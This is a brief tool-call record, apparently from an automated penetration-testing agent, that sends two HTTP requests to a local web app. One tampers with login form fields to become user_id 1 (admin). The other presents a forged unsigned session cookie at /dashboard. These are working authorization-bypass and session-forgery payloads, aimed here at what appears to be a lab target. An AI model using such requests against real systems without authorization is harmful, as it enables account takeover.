# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"若 Set-Cookie 的 user_id 变为 1 则越权登录成功","identifier":"post_password_username_admin","params":{"form":{"password":"test","user_id":"1","username":"admin"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/password/test"},"reason":"在密码页 POST 中把 username 改为 admin，观察 session user_id 是否跟随","tool_name":"do_http_request"},{"expectations":"若接受未签名 cookie 则返回 200 而非 500","identifier":"forged_unsigned_cookie","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ"},"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/dashboard"},"reason":"测试未签名/篡改的 session cookie 是否被接受","tool_name":"do_http_request"}],"identifier":"test_login_field_tamper"}
```

